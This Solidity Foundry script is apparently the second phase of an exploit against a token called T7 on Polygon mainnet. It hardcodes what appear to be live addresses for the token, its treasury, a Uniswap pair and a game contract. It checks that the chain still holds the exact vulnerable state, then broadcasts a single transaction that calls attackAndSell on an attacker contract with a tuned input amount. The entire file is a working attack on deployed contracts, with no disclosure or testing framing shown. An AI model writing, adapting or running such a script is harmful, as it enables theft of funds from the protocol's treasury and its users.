// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import {WarpT7Attacker} from "../src/WarpT7Attacker.sol";

interface Vm {
    function startBroadcast(uint256) external;
    function startBroadcast() external;
    function stopBroadcast() external;
    function envOr(string calldata, uint256) external view returns (uint256);
    function envAddress(string calldata) external view returns (address);
}
interface IERC20 { function totalSupply() external view returns (uint256); function balanceOf(address) external view returns (uint256); }
interface IT7Treasury { function excessReserves() external view returns (uint256); }
interface IUniswapV2Pair { function getReserves() external view returns (uint112, uint112, uint32); }
interface IPlanets { function onPlanet(address, uint256) external view returns (bool); function getDockedInfo(uint256) external view returns (uint256, uint256, uint256); }

/// @notice Phase 2 broadcast script (ONE atomic tx) after ship 28 arrives at planet 2.
/// env: ATTACKER_CONTRACT (from phase 1), PRIVATE_KEY (broadcast), RPC_URL_POLYGON, optional ATTACK_X.
contract Attack {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    IERC20 constant T7 = IERC20(0x74f2FdE099061460ead6C04a6b374Cb739d2141e);
    IT7Treasury constant TREASURY = IT7Treasury(0x278a9818A31A3ED59005D45ab6b635De46474C0E);
    IUniswapV2Pair constant PAIR = IUniswapV2Pair(0x33CE2f3762705CEB9f7d2489a42819F74695A6c1);
    IPlanets constant PLANETS = IPlanets(0x11066d990140083CD74d1F2B67ca7dfDae28aedB);

    function run() external {
        require(block.chainid == 137, "Polygon only (137)");
        address atk = vm.envAddress("ATTACKER_CONTRACT");
        require(atk.code.length > 0, "ATTACKER_CONTRACT has no code");
        
        uint256 x = vm.envOr("ATTACK_X", uint256(16_880_000_000)); // 16.88 t7, verified near-optimal
        // Preflight exact vulnerable state at fresh pin block 99980754.
        require(T7.totalSupply() == 614972919440, "t7 supply changed");
        require(TREASURY.excessReserves() == 46_230_930_567, "excessReserves changed");
        (uint112 r0, uint112 r1, ) = PAIR.getReserves();
        require(r0 == 16890980373 && r1 == 10339504370826661345, "pair reserves changed");
        require(uint256(r0) > x, "x >= pair reserve");
        require(PLANETS.onPlanet(atk, 2), "attacker not on planet 2 yet");
        (uint256 arrival, uint256 planetId, ) = PLANETS.getDockedInfo(28);
        require(planetId == 2 && block.timestamp > arrival, "still traveling");

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        if (pk != 0) vm.startBroadcast(pk); else vm.startBroadcast();
        WarpT7Attacker(payable(atk)).attackAndSell(x);
        vm.stopBroadcast();
    }
}
